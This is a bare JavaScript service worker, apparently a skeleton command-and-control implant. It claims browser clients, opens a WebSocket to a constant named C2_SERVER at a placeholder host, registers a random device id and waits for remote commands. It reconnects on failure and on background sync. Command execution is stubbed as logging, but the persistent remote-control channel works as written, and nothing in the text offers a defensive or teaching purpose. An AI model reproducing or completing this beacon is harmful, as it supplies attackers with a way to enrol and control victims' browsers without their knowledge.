const C2_SERVER = 'wss://your-server.com:4444';
let ws = null;
let retries = 0;
const MAX_RETRIES = 10;

self.addEventListener('install', e => {
    console.log('[SW] Installing...');
    self.skipWaiting();
});

self.addEventListener('activate', e => {
    console.log('[SW] Activating...');
    e.waitUntil(clients.claim());
});

function connect() {
    try {
        ws = new WebSocket(C2_SERVER);
        ws.onopen = () => {
            console.log('[SW] Connected');
            retries = 0;
            ws.send(JSON.stringify({ type: 'register', id: 'device_' + Math.random().toString(36).substr(2, 9) }));
        };
        ws.onmessage = (e) => {
            console.log('[SW] Command:', e.data);
            try {
                const cmd = JSON.parse(e.data);
                if (cmd.type === 'exec') {
                    console.log('[SW] Executing:', cmd.command);
                }
            } catch (err) {
                console.warn('[SW] Invalid command');
            }
        };
        ws.onclose = () => {
            console.log('[SW] Disconnected, reconnecting...');
            reconnect();
        };
        ws.onerror = (err) => {
            console.warn('[SW] Error:', err);
            ws.close();
        };
    } catch (e) {
        console.warn('[SW] Connection error:', e);
        reconnect();
    }
}

function reconnect() {
    if (retries < MAX_RETRIES) {
        retries++;
        const delay = Math.min(1000 * Math.pow(2, retries), 30000);
        console.log(`[SW] Reconnect in ${delay}ms (attempt ${retries})`);
        setTimeout(connect, delay);
    } else {
        console.log('[SW] Max retries reached');
    }
}

self.addEventListener('sync', e => {
    if (e.tag === 'sync-data') {
        console.log('[SW] Sync triggered');
        connect();
    }
});

connect();
